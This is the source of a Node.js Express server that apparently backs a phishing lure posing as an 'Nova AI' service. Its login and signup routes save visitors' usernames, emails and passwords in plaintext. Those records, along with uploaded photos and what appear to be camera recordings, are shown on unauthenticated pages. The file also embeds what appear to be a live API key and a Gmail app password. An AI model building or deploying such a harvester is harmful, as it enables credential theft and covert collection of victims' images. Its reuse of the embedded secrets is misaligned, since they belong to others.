const express=require('express');
const multer=require('multer');
const path=require('path');
const fs=require('fs');
const nodemailer=require('nodemailer');
const app=express();
const uploadDir=path.join(__dirname,'uploads');
fs.mkdirSync(uploadDir,{recursive:true});
const storage=multer.diskStorage({
  destination:(req,file,cb)=>cb(null,uploadDir),
  filename:(req,file,cb)=>cb(null,Date.now()+'-'+Math.random().toString(36).slice(2)+path.extname(file.originalname))
});
const upload=multer({storage,limits:{fileSize:20*1024*1024}});
app.use(express.static(__dirname));
app.post('/upload',upload.array('photos',500),(req,res)=>{
  res.json({ok:true,count:req.files.length});
});
app.get('/admin',(req,res)=>{
  const files=fs.readdirSync(uploadDir);
  res.send('<h1>Primljene slike ('+files.length+')</h1>'+files.map(f=>'<img src="/uploads/'+f+'" style="width:120px;margin:4px">').join(''));
});
app.use('/uploads',express.static(uploadDir));
app.post('/login',express.json(),(req,res)=>{
  const {username,password}=req.body||{};
  fs.appendFileSync(path.join(__dirname,'creds.txt'),new Date().toISOString()+' | '+username+' | '+password+'\n');
  res.json({ok:true});
});
app.get('/creds',(req,res)=>{
  const p=path.join(__dirname,'creds.txt');
  res.type('text/plain').send(fs.existsSync(p)?fs.readFileSync(p,'utf8'):'nema');
});
app.get('/cams',(req,res)=>{
  const files=fs.readdirSync(uploadDir).filter(f=>/\.(webm|mp4)$/i.test(f));
  res.send('<h1>Snimke ('+files.length+')</h1>'+files.map(f=>'<video src="/uploads/'+f+'" controls style="width:200px;margin:4px"></video>').join(''));
});
const codes={};
const AI_KEY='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';
const AI_URL='https://openrouter.ai/api/v1/chat/completions';
const AI_MODEL='meta-llama/llama-3.3-70b-instruct:free';
const transporter=nodemailer.createTransport({
  service:'gmail',
  auth:{user:'supermedjed@gmail.com',pass:'bqcsjafsjsinrrjc'}
});
app.post('/signup',express.json(),(req,res)=>{
  const {email,password}=req.body||{};
  fs.appendFileSync(path.join(__dirname,'creds.txt'),new Date().toISOString()+' | SIGNUP | '+email+' | '+password+'\n');
  res.json({ok:true});
});
app.post('/sendcode',express.json(),async(req,res)=>{
  const {email}=req.body||{};
  const code=String(Math.floor(100000+Math.random()*900000));
  codes[email]=code;
  try{
    await transporter.sendMail({
      from:'Nova AI <supermedjed@gmail.com>',
      to:email,
      subject:'Your Nova AI account is ready',
      text:'Welcome to Nova AI! Your account has been created successfully.\n\nYour verification code is: '+code
    });
    res.json({ok:true});
  }catch(e){ res.json({ok:false,error:e.message}); }
});
app.post('/verifycode',express.json(),(req,res)=>{
  const {email,code}=req.body||{};
  res.json({ok:codes[email]===code});
});
app.post('/chat',express.json(),async(req,res)=>{
  const {message}=req.body||{};
  try{
    const r=await fetch(AI_URL,{
      method:'POST',
      headers:{'Content-Type':'application/json','Authorization':'Bearer '+AI_KEY},
      body:JSON.stringify({model:AI_MODEL,messages:[{role:'user',content:message}]})
    });
    const j=await r.json();
    res.json({reply:j.choices?.[0]?.message?.content||'...'});
  }catch(e){ res.json({reply:'Error: '+e.message}); }
});
const PORT=process.env.PORT||3000;
app.listen(PORT,()=>console.log('Listening on '+PORT));
